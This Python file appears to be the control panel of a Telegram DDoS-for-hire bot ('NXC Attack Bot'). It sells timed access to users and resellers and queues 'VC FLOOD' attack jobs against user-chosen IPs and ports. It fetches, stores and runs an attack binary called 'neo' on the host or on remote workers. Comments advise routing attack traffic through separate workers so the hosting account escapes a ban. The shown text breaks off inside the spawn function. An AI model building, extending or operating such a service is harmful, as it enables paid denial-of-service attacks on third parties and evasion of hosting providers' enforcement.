import os
import sqlite3
import logging
import threading
import time
import random
import string
import csv
import shutil
import schedule
from datetime import datetime, timedelta
from telegram import Update, KeyboardButton, ReplyKeyboardMarkup, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters, CallbackQueryHandler
import json
import base64
import subprocess
import hashlib

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
BINARY_FILE_NAME = "neo"
BINARY_STORAGE_PATH = os.environ.get("BINARY_PATH", "stored_binary.bin")

# ---- Built-in runner: attack traffic goes straight out of this host ----
RUNNER_URL = os.environ.get("RUNNER_URL", "").rstrip("/")   # empty = built-in runner
RUNNER_TOKEN = os.environ.get("RUNNER_TOKEN", "")
RUNNER_TIMEOUT = 15

# ---- Worker mode (default): Railway sirf control panel. Attack traffic worker se jata hai. ----
# Railway account ban se bachne ke liye LOCAL_RUNNER ko 1 mat karo.
LOCAL_RUNNER = os.environ.get("LOCAL_RUNNER", "0") == "1"
WORKER_TOKEN = os.environ.get("WORKER_TOKEN") or hashlib.sha256(
    ("worker:" + BOT_TOKEN).encode()).hexdigest()[:24]
WORKER_ONLINE_WINDOW = 25   # sec

NEO_PATH = os.environ.get("NEO_PATH", os.path.join(os.path.dirname(os.path.abspath(__file__)), "neo"))
def _load_admin_ids():
    """Owner/Admin IDs: hosting Variables se padho (OWNER_ID ya ADMIN_IDS, comma separated).
    Variable na mile to neeche wale default IDs use honge."""
    raw = (os.environ.get("OWNER_ID") or os.environ.get("ADMIN_IDS") or "").strip()
    ids = []
    for part in raw.replace(";", ",").split(","):
        part = part.strip()
        if part.isdigit():
            ids.append(int(part))
    return ids or [8858960536, 8874685867]

ADMIN_IDS = _load_admin_ids()
DB_PATH = os.environ.get("DB_PATH", "bot_database.db")


temp_data = {}

current_attacks = {} 
attack_lock = threading.Lock()
cooldown_until = 0
COOLDOWN_DURATION = 40
MAINTENANCE_MODE = False
MAX_ATTACKS = 40
MAX_CONCURRENT_ATTACKS = 1

ATTACK_METHODS = ["VC FLOOD"]
DEFAULT_DURATION = 30  # seconds, fixed for VC FLOOD

# ==================== WORKER QUEUE (control plane) ====================

def _wdb():
    conn = sqlite3.connect(DB_PATH, timeout=25)
    try:
        conn.execute("PRAGMA journal_mode=WAL")
    except Exception:
        pass
    return conn


def init_worker_db():
    conn = _wdb()
    conn.executescript("""
    CREATE TABLE IF NOT EXISTS jobs (
        id TEXT PRIMARY KEY,
        user_id INTEGER,
        ip TEXT,
        port INTEGER,
        duration INTEGER,
        method TEXT,
        status TEXT DEFAULT 'pending',
        created REAL,
        started REAL,
        finished REAL,
        worker TEXT,
        detail TEXT
    );
    CREATE TABLE IF NOT EXISTS workers (
        name TEXT PRIMARY KEY,
        host TEXT,
        last_seen REAL DEFAULT 0,
        active INTEGER DEFAULT 0,
        jobs_done INTEGER DEFAULT 0
    );
    """)
    conn.commit()
    conn.close()


def worker_touch(name, host=""):
    now = time.time()
    try:
        conn = _wdb()
        conn.execute(
            "INSERT INTO workers (name, host, last_seen) VALUES (?, ?, ?) "
            "ON CONFLICT(name) DO UPDATE SET last_seen=excluded.last_seen, "
            "host=CASE WHEN excluded.host != '' THEN excluded.host ELSE workers.host END",
            (name or "worker", host or "", now))
        conn.commit()
        conn.close()
    except Exception as e:
        logger.error(f"worker_touch: {e}")


def workers_online():
    out = []
    try:
        conn = _wdb()
        rows = conn.execute(
            "SELECT name, host, last_seen, jobs_done FROM workers WHERE last_seen > ? "
            "ORDER BY last_seen DESC", (time.time() - WORKER_ONLINE_WINDOW,)).fetchall()
        conn.close()
        for r in rows:
            out.append({"name": r[0], "host": r[1] or "", "last_seen": r[2], "jobs_done": r[3] or 0})
    except Exception as e:
        logger.error(f"workers_online: {e}")
    return out


def count_pending_jobs():
    try:
        conn = _wdb()
        n = conn.execute("SELECT COUNT(*) FROM jobs WHERE status='pending'").fetchone()[0]
        conn.close()
        return int(n)
    except Exception:
        return 0


def active_jobs_count():
    try:
        conn = _wdb()
        n = conn.execute("SELECT COUNT(*) FROM jobs WHERE status='running'").fetchone()[0]
        conn.close()
        return int(n)
    except Exception:
        return 0


def enqueue_job(user_id, ip, port, duration, method):
    jid = "job_%d_%d" % (int(time.time() * 1000), random.randint(100, 999))
    conn = _wdb()
    conn.execute(
        "INSERT INTO jobs (id, user_id, ip, port, duration, method, status, created) "
        "VALUES (?, ?, ?, ?, ?, ?, 'pending', ?)",
        (jid, int(user_id or 0), str(ip), int(port), int(duration), str(method), time.time()))
    conn.commit()
    conn.close()
    return jid


def claim_next_job(worker_name):
    now = time.time()
    try:
        conn = _wdb()
        conn.execute(
            "UPDATE jobs SET status='done', finished=?, detail='expired' "
            "WHERE status='running' AND started + duration + 30 < ?", (now, now))
        row = conn.execute(
            "SELECT id, user_id, ip, port, duration, method FROM jobs "
            "WHERE status='pending' ORDER BY created LIMIT 1").fetchone()
        if not row:
            conn.commit()
            conn.close()
            return None
        conn.execute("UPDATE jobs SET status='running', started=?, worker=? WHERE id=?",
                     (now, worker_name, row[0]))
        conn.commit()
        conn.close()
        return {"id": row[0], "user_id": row[1], "ip": row[2], "port": row[3],
                "duration": row[4], "method": row[5]}
    except Exception as e:
        logger.error(f"claim_next_job: {e}")
        return None


def finish_job(job_id, status="done", detail=""):
    try:
        conn = _wdb()
        cur = conn.execute("UPDATE jobs SET status=?, finished=?, detail=? WHERE id=?",
                           (status[:20], time.time(), detail[:300], job_id))
        conn.commit()
        conn.close()
        return cur.rowcount > 0
    except Exception as e:
        logger.error(f"finish_job: {e}")
        return False


def db_binary_size():
    try:
        conn = sqlite3.connect(DB_PATH, timeout=15)
        cur = conn.cursor()
        cur.execute('CREATE TABLE IF NOT EXISTS binary_store (id INTEGER PRIMARY KEY, data BLOB, updated TEXT)')
        row = cur.execute('SELECT length(data) FROM binary_store WHERE id = 1').fetchone()
        conn.close()
        return int(row[0]) if row and row[0] else 0
    except Exception:
        return 0


def init_database():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY,
            username TEXT,
            role TEXT,
            expiry TEXT,
            banned INTEGER DEFAULT 0,
            ban_reason TEXT,
            added_by INTEGER,
            added_date TEXT,
            custom_attack_limit INTEGER,
            failed_attacks INTEGER DEFAULT 0,
            referral_code TEXT UNIQUE,
            referred_by INTEGER,
            total_attacks INTEGER DEFAULT 0
        )
    ''')
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS attacks (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER,
            ip TEXT,
            port INTEGER,
            duration INTEGER,
            method TEXT,
            start_time REAL,
            end_time REAL,
            status TEXT,
            success_rate REAL,
            servers_used INTEGER
        )
    ''')
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS tokens (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            token TEXT,
            username TEXT,
            repo TEXT,
            added_date TEXT,
            status TEXT,
            health_score INTEGER DEFAULT 100,
            total_attacks INTEGER DEFAULT 0,
            last_used REAL,
            priority INTEGER DEFAULT 1
        )
    ''')
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS referrals (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            referrer_id INTEGER,
            referred_id INTEGER,
            bonus_days INTEGER,
            created_at REAL
        )
    ''')
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS activity_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER,
            action TEXT,
            details TEXT,
            timestamp REAL
        )
    ''')
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS revenue (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            transaction_type TEXT,
            amount REAL,
            user_id INTEGER,
            date TEXT,
            description TEXT
        )
    ''')
    
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS scheduled_attacks (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER,
            ip TEXT,
            port INTEGER,
            duration INTEGER,
            method TEXT,
            scheduled_time REAL,
            executed INTEGER DEFAULT 0
        )
    ''')
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS settings (
            key TEXT PRIMARY KEY,
            value TEXT
        )
    ''')
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS trial_keys (
            key TEXT PRIMARY KEY,
            hours INTEGER,
            expiry REAL,
            used INTEGER DEFAULT 0,
            used_by INTEGER,
            created_at REAL,
            created_by INTEGER
        )
    ''')
    

    cursor.execute('''
        CREATE TABLE IF NOT EXISTS pending_users (
            user_id INTEGER PRIMARY KEY,
            username TEXT,
            request_date TEXT
        )
    ''')
    
    conn.commit()
    conn.close()
    

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    for admin_id in ADMIN_IDS:
        cursor.execute('SELECT user_id FROM users WHERE user_id = ?', (admin_id,))
        if not cursor.fetchone():
            ref_code = generate_referral_code()
            cursor.execute('''
                INSERT INTO users (user_id, username, role, expiry, added_by, added_date, referral_code)
                VALUES (?, ?, ?, ?, ?, ?, ?)
            ''', (admin_id, f"owner_{admin_id}", "primary_owner", "LIFETIME", admin_id, 
                  datetime.now().strftime("%Y-%m-%d %H:%M:%S"), ref_code))
    conn.commit()
    conn.close()
    

    set_setting('maintenance_mode', '0')
    set_setting('cooldown_duration', '40')
    set_setting('max_attacks', '40')
    set_setting('max_concurrent_attacks', '3')
    set_setting('auto_ban_threshold', '5')
    set_setting('welcome_message', '⚡ Welcome to NXC Attack Bot!')
    set_setting('referral_bonus_days', '3')
    set_setting('rate_limit_seconds', '5')



def log_activity(user_id, action, details=""):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        INSERT INTO activity_logs (user_id, action, details, timestamp)
        VALUES (?, ?, ?, ?)
    ''', (user_id, action, details, time.time()))
    conn.commit()
    conn.close()

def add_revenue(transaction_type, amount, user_id, description=""):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        INSERT INTO revenue (transaction_type, amount, user_id, date, description)
        VALUES (?, ?, ?, ?, ?)
    ''', (transaction_type, amount, user_id, datetime.now().strftime("%Y-%m-%d"), description))
    conn.commit()
    conn.close()

def get_setting(key, default=None):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT value FROM settings WHERE key = ?', (key,))
    result = cursor.fetchone()
    conn.close()
    return result[0] if result else default

def set_setting(key, value):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)', (key, str(value)))
    conn.commit()
    conn.close()

def generate_referral_code():

    while True:
        code = f"REF-{''.join(random.choices(string.ascii_uppercase + string.digits, k=8))}"
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('SELECT user_id FROM users WHERE referral_code = ?', (code,))
        if not cursor.fetchone():
            conn.close()
            return code
        conn.close()

# ==================== USER MANAGEMENT FUNCTIONS ====================

def is_user_banned(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT banned FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] == 1

def ban_user(user_id, reason="No reason provided"):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('UPDATE users SET banned = 1, ban_reason = ? WHERE user_id = ?', (reason, user_id))
    conn.commit()
    conn.close()

def unban_user(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('UPDATE users SET banned = 0, ban_reason = NULL WHERE user_id = ?', (user_id,))
    conn.commit()
    conn.close()

def search_users(query):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        SELECT user_id, username, role, expiry, banned 
        FROM users 
        WHERE CAST(user_id AS TEXT) LIKE ? OR username LIKE ?
        LIMIT 20
    ''', (f'%{query}%', f'%{query}%'))
    results = cursor.fetchall()
    conn.close()
    return results

def get_user_info(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT * FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result

def is_primary_owner(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT role FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] == "primary_owner"

def is_owner(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT role FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] in ["primary_owner", "owner", "limited_owner"]

def is_admin(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT role FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] == "admin"

def is_reseller(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT role FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] == "reseller"

def is_approved_user(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT expiry FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    if result:
        expiry = result[0]
        if expiry == "LIFETIME":
            conn.close()
            return True
        try:
            expiry_time = float(expiry)
            if time.time() < expiry_time:
                conn.close()
                return True
            else:
                cursor.execute('DELETE FROM users WHERE user_id = ?', (user_id,))
                conn.commit()
        except:
            pass
    conn.close()
    return False

def can_user_attack(user_id):

    if is_user_banned(user_id):
        return False
    maintenance = int(get_setting('maintenance_mode', '0'))
    if maintenance and not (is_owner(user_id) or is_admin(user_id)):
        return False
    return is_owner(user_id) or is_admin(user_id) or is_reseller(user_id) or is_approved_user(user_id)

def get_user_attack_limit(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT custom_attack_limit FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    if result and result[0]:
        return result[0]
    return int(get_setting('max_attacks', '40'))

def get_user_attack_count(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT total_attacks FROM users WHERE user_id = ? ', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result[0] if result else 0

def increment_failed_attacks(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('UPDATE users SET failed_attacks = failed_attacks + 1 WHERE user_id = ?', (user_id,))
    cursor.execute('SELECT failed_attacks FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.commit()
    conn.close()
    
    if result:
        failed_count = result[0]
        threshold = int(get_setting('auto_ban_threshold', '5'))
        if failed_count >= threshold:
            ban_user(user_id, f"Auto-banned: {failed_count} failed attacks")
            return True
    return False



def log_attack(user_id, ip, port, duration, method, start_time, end_time, status, success_rate, servers_used):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        INSERT INTO attacks (user_id, ip, port, duration, method, start_time, end_time, status, success_rate, servers_used)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    ''', (user_id, ip, port, duration, method, start_time, end_time, status, success_rate, servers_used))
    cursor.execute('UPDATE users SET total_attacks = total_attacks + 1 WHERE user_id = ?', (user_id,))
    conn.commit()
    conn.close()

def get_user_attack_history(user_id, limit=10):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        SELECT ip, port, duration, method, start_time, status, success_rate
        FROM attacks
        WHERE user_id = ?
        ORDER BY start_time DESC
        LIMIT ?
    ''', (user_id, limit))
    results = cursor.fetchall()
    conn.close()
    return results

def get_attack_statistics():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    

    cursor.execute('SELECT COUNT(*) FROM attacks')
    total_attacks = cursor.fetchone()[0]
    

    cursor.execute('SELECT COUNT(*) FROM attacks WHERE status = "completed"')
    successful_attacks = cursor.fetchone()[0]
    

    cursor.execute('SELECT AVG(success_rate) FROM attacks WHERE success_rate IS NOT NULL')
    avg_success_rate = cursor.fetchone()[0] or 0
    

    cursor.execute('''
        SELECT u.username, COUNT(a.id) as attack_count
        FROM attacks a
        JOIN users u ON a.user_id = u.user_id
        GROUP BY a.user_id
        ORDER BY attack_count DESC
        LIMIT 5
    ''')
    top_users = cursor.fetchall()
    
    conn.close()
    
    return {
        'total_attacks': total_attacks,
        'successful_attacks': successful_attacks,
        'avg_success_rate': avg_success_rate,
        'top_users': top_users
    }

def can_start_attack(user_id):

    if is_user_banned(user_id):
        return False, "🚫 **YOU ARE BANNED**\nYour account has been banned."
    
    maintenance = int(get_setting('maintenance_mode', '0'))
    if maintenance and not (is_owner(user_id) or is_admin(user_id)):
        return False, "⚠️ **MAINTENANCE MODE**\n━━━━━━━━━━━━━━━━━━━━\nBot is under maintenance. Please wait."
    
    user_limit = get_user_attack_limit(user_id)
    user_count = get_user_attack_count(user_id)
    if user_count >= user_limit:
        return False, f"⚠️ **MAXIMUM ATTACK LIMIT REACHED**\n━━━━━━━━━━━━━━━━━━━━\nYou have used all {user_limit} attack(s). Contact admin for more."
    
    max_concurrent = int(get_setting('max_concurrent_attacks', '3'))
    if len(current_attacks) >= max_concurrent:
        return False, f"⚠️ **TOO MANY CONCURRENT ATTACKS**\n━━━━━━━━━━━━━━━━━━━━\nMaximum {max_concurrent} attacks can run simultaneously."
    
    return True, "✅ Ready to start attack"

def start_attack(attack_id, ip, port, duration, user_id, method):

    current_attacks[attack_id] = {
        "ip": ip,
        "port": port,
        "time": duration,
        "user_id": user_id,
        "method": method,
        "start_time": time.time(),
        "estimated_end_time": time.time() + int(duration)
    }

def finish_attack(attack_id, success_rate=100, servers_used=0):

    if attack_id in current_attacks:
        attack = current_attacks[attack_id]
        log_attack(
            attack['user_id'],
            attack['ip'],
            attack['port'],
            attack['time'],
            attack['method'],
            attack['start_time'],
            time.time(),
            'completed',
            success_rate,
            servers_used
        )
        del current_attacks[attack_id]

def stop_attack(attack_id):

    if attack_id in current_attacks:
        attack = current_attacks[attack_id]
        log_attack(
            attack['user_id'],
            attack['ip'],
            attack['port'],
            attack['time'],
            attack['method'],
            attack['start_time'],
            time.time(),
            'stopped',
            0,
            0
        )
        del current_attacks[attack_id]

def schedule_attack(user_id, ip, port, duration, method, scheduled_time):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        INSERT INTO scheduled_attacks (user_id, ip, port, duration, method, scheduled_time)
        VALUES (?, ?, ?, ?, ?, ?)
    ''', (user_id, ip, port, duration, method, scheduled_time))
    conn.commit()
    conn.close()



def add_token_to_db(token, username, repo):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        INSERT INTO tokens (token, username, repo, added_date, status)
        VALUES (?, ?, ?, ?, ?)
    ''', (token, username, repo, datetime.now().strftime("%Y-%m-%d %H:%M:%S"), 'active'))
    conn.commit()
    conn.close()

def get_all_tokens():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT * FROM tokens WHERE status = "active" ORDER BY priority DESC, health_score DESC')
    results = cursor.fetchall()
    conn.close()
    return results

def update_token_health(token_id, health_score):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('UPDATE tokens SET health_score = ? WHERE id = ?', (health_score, token_id))
    conn.commit()
    conn.close()

def increment_token_usage(token_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        UPDATE tokens 
        SET total_attacks = total_attacks + 1, last_used = ? 
        WHERE id = ?
    ''', (time.time(), token_id))
    conn.commit()
    conn.close()

def get_token_statistics():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        SELECT username, repo, total_attacks, health_score, priority, last_used
        FROM tokens
        WHERE status = "active"
        ORDER BY total_attacks DESC
    ''')
    results = cursor.fetchall()
    conn.close()
    return results

def check_token_health():
    """No GitHub tokens any more: just report built-in runner health."""
    if runner_neo_ready():
        return 1, 0
    return 0, 1


def redeem_referral_code(user_id, referral_code):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    

    cursor.execute('SELECT user_id FROM users WHERE referral_code = ?', (referral_code,))
    referrer = cursor.fetchone()
    
    if not referrer:
        conn.close()
        return False, "Invalid referral code"
    
    referrer_id = referrer[0]
    
    if referrer_id == user_id:
        conn.close()
        return False, "Cannot use your own referral code"
    

    cursor.execute('SELECT referred_by FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    if result and result[0]:
        conn.close()
        return False, "You have already used a referral code"
    

    bonus_days = int(get_setting('referral_bonus_days', '3'))
    
 
    cursor.execute('SELECT expiry FROM users WHERE user_id = ?', (referrer_id,))
    expiry_result = cursor.fetchone()
    if expiry_result:
        current_expiry = expiry_result[0]
        if current_expiry != "LIFETIME":
            try:
                expiry_timestamp = float(current_expiry)
                new_expiry = expiry_timestamp + (bonus_days * 24 * 60 * 60)
                cursor.execute('UPDATE users SET expiry = ? WHERE user_id = ?', (str(new_expiry), referrer_id))
            except:
                pass
    

    cursor.execute('UPDATE users SET referred_by = ? WHERE user_id = ?', (referrer_id, user_id))
    

    cursor.execute('''
        INSERT INTO referrals (referrer_id, referred_id, bonus_days, created_at)
        VALUES (?, ?, ?, ?)
    ''', (referrer_id, user_id, bonus_days, time.time()))
    
    conn.commit()
    conn.close()
    
    return True, f"✅ Referral code applied! Referrer gets {bonus_days} bonus days."

def get_referral_stats(user_id):

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    

    cursor.execute('SELECT referral_code FROM users WHERE user_id = ?', (user_id,))
    ref_code = cursor.fetchone()
    

    cursor.execute('SELECT COUNT(*) FROM referrals WHERE referrer_id = ?', (user_id,))
    total_referrals = cursor.fetchone()[0]
    

    cursor.execute('SELECT SUM(bonus_days) FROM referrals WHERE referrer_id = ?', (user_id,))
    bonus_earned = cursor.fetchone()[0] or 0
    
    conn.close()
    
    return {
        'referral_code': ref_code[0] if ref_code else None,
        'total_referrals': total_referrals,
        'bonus_days_earned': bonus_earned
    }



def export_users_csv():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT user_id, username, role, expiry, banned FROM users')
    users = cursor.fetchall()
    conn.close()
    
    filename = f"users_export_{int(time.time())}.csv"
    with open(filename, 'w', newline='') as f:
        writer = csv.writer(f)
        writer.writerow(['UserID', 'Username', 'Role', 'Expiry', 'Banned'])
        writer.writerows(users)
    
    return filename

def import_users_csv(filepath):

    imported = 0
    skipped = 0
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    
    with open(filepath, 'r') as f:
        reader = csv.DictReader(f)
        for row in reader:
            try:
                user_id = int(row['UserID'])
                username = row['Username']
                role = row['Role']
                expiry = row['Expiry']
                
                cursor.execute('SELECT user_id FROM users WHERE user_id = ?', (user_id,))
                if cursor.fetchone():
                    skipped += 1
                    continue
                
                ref_code = generate_referral_code()
                cursor.execute('''
                    INSERT INTO users (user_id, username, role, expiry, added_date, referral_code)
                    VALUES (?, ?, ?, ?, ?, ?)
                ''', (user_id, username, role, expiry, datetime.now().strftime("%Y-%m-%d %H:%M:%S"), ref_code))
                imported += 1
            except Exception as e:
                logger.error(f"Error importing user: {e}")
                skipped += 1
    
    conn.commit()
    conn.close()
    
    return imported, skipped



def backup_database():

    backup_filename = f"backup_{int(time.time())}.db"
    shutil.copy2(DB_PATH, backup_filename)
    return backup_filename

def restore_database(backup_path):

    shutil.copy2(backup_path, DB_PATH)


def cleanup_old_data():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cutoff_time = time.time() - (30 * 24 * 60 * 60)
    cursor.execute('DELETE FROM attacks WHERE start_time < ?', (cutoff_time,))
    cursor.execute('DELETE FROM activity_logs WHERE timestamp < ?', (cutoff_time,))
    deleted = cursor.rowcount
    conn.commit()
    conn.close()
    logger.info(f"Cleaned up {deleted} old records")

def cleanup_expired_users():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT user_id, expiry FROM users WHERE role = "user"')
    users = cursor.fetchall()
    
    removed = 0
    for user_id, expiry in users:
        if expiry != "LIFETIME":
            try:
                expiry_time = float(expiry)
                if time.time() > expiry_time:
                    cursor.execute('DELETE FROM users WHERE user_id = ?', (user_id,))
                    removed += 1
            except:
                pass
    
    conn.commit()
    conn.close()
    logger.info(f"Removed {removed} expired users")

def check_scheduled_attacks():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    current_time = time.time()
    cursor.execute('''
        SELECT id, user_id, ip, port, duration, method
        FROM scheduled_attacks
        WHERE scheduled_time <= ? AND executed = 0
    ''', (current_time,))
    attacks = cursor.fetchall()
    
    for attack_id, user_id, ip, port, duration, method in attacks:

        logger.info(f"Executing scheduled attack {attack_id} for user {user_id}")
        cursor.execute('UPDATE scheduled_attacks SET executed = 1 WHERE id = ?', (attack_id,))
    
    conn.commit()
    conn.close()

def send_renewal_reminders():

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    

    current_time = time.time()
    reminder_time = current_time + (24 * 60 * 60)
    
    cursor.execute('''
        SELECT user_id, username, expiry
        FROM users
        WHERE expiry != "LIFETIME" AND CAST(expiry AS REAL) BETWEEN ? AND ?
    ''', (current_time, reminder_time))
    
    users = cursor.fetchall()
    conn.close()
    
    return users

def run_scheduled_tasks():

    schedule.every().day.at("00:00").do(cleanup_old_data)
    schedule.every().day.at("01:00").do(cleanup_expired_users)
    schedule.every(5).minutes.do(check_scheduled_attacks)
    schedule.every().day.at("12:00").do(send_renewal_reminders)
    
    while True:
        schedule.run_pending()
        time.sleep(60)


def save_binary_file(binary_content):
    """Save neo binary to disk AND into the database (survives restarts)."""
    ok = False
    try:
        with open(BINARY_STORAGE_PATH, 'wb') as f:
            f.write(binary_content)
    except Exception as e:
        logger.error(f"Error saving binary file: {e}")
    try:
        conn = sqlite3.connect(DB_PATH)
        cur = conn.cursor()
        cur.execute('CREATE TABLE IF NOT EXISTS binary_store (id INTEGER PRIMARY KEY, data BLOB, updated TEXT)')
        cur.execute('DELETE FROM binary_store')
        cur.execute('INSERT INTO binary_store (id, data, updated) VALUES (1, ?, ?)',
                    (sqlite3.Binary(binary_content), datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit()
        conn.close()
    except Exception as e:
        logger.error(f"Error saving binary to db: {e}")
        return materialize_binary(binary_content) and False
    ok = materialize_binary(binary_content)
    return ok


def load_binary_file():
    try:
        if os.path.exists(BINARY_STORAGE_PATH):
            with open(BINARY_STORAGE_PATH, 'rb') as f:
                data = f.read()
            if data:
                return data
    except Exception as e:
        logger.error(f"Error loading binary: {e}")
    try:
        conn = sqlite3.connect(DB_PATH)
        cur = conn.cursor()
        cur.execute('CREATE TABLE IF NOT EXISTS binary_store (id INTEGER PRIMARY KEY, data BLOB, updated TEXT)')
        row = cur.execute('SELECT data FROM binary_store WHERE id = 1').fetchone()
        conn.close()
        if row and row[0]:
            return bytes(row[0])
    except Exception as e:
        logger.error(f"Error loading binary from db: {e}")
    return None


def materialize_binary(binary_content):
    """Write the binary to NEO_PATH and make it executable."""
    try:
        with open(NEO_PATH, 'wb') as f:
            f.write(binary_content)
        os.chmod(NEO_PATH, 0o755)
        return True
    except Exception as e:
        logger.error(f"Error writing neo binary: {e}")
        return False


def restore_binary_on_start():
    """On boot: if neo is missing on disk, put it back from env or DB."""
    if os.path.exists(NEO_PATH) and os.path.getsize(NEO_PATH) > 0:
        try:
            os.chmod(NEO_PATH, 0o755)
        except Exception:
            pass
        return True
    b64 = os.environ.get("NEO_B64", "").strip()
    if b64:
        try:
            if materialize_binary(base64.b64decode(b64)):
                return True
        except Exception as e:
            logger.warning(f"NEO_B64 decode failed: {e}")
    url = os.environ.get("NEO_URL", "").strip()
    if url:
        try:
            import urllib.request
            with urllib.request.urlopen(url, timeout=60) as r:
                data = r.read()
            if data and materialize_binary(data):
                logger.info(f"neo downloaded from NEO_URL ({len(data)} bytes)")
                return True
        except Exception as e:
            logger.warning(f"NEO_URL download failed: {e}")
    data = load_binary_file()
    if data:
        return materialize_binary(data)
    return False


# ---------------- built-in runner (no GitHub, no extra server) ----------------

_neo_lock = threading.Lock()
_neo_procs = {}   # pid -> {"proc": Popen, "end": ts}


def runner_neo_ready():
    if os.path.exists(NEO_PATH) and os.path.getsize(NEO_PATH) > 0:
        return True
    try:
        if os.path.exists(BINARY_STORAGE_PATH) and os.path.getsize(BINARY_STORAGE_PATH) > 0:
            return True
    except Exception:
        pass
    return db_binary_size() > 0


def _neo_kill_all():
    stopped = 0
    with _neo_lock:
        for pid, info in list(_neo_procs.items()):
            p = info["proc"]
            try:
                if p.poll() is None:
                    p.kill()
                    stopped += 1
            except Exception:
                pass
            _neo_procs.pop(pid, None)
    return stopped


def _neo_reaper():
    while True:
        time.sleep(2)
        now = time.time()
        with _neo_lock:
            for pid, info in list(_neo_procs.items()):
                p = info["proc"]
                if p.poll() is not None or now >= info["end"]:
                    try:
                        if p.poll() is None:
                            p.kill()
                    except Exception:
                        pass
                    _neo_procs.pop(pid, None)


def runner_spawn(ip, port, duration, method, workers=None):
    if not runner_neo_ready():
        return False, "neo binary missing"
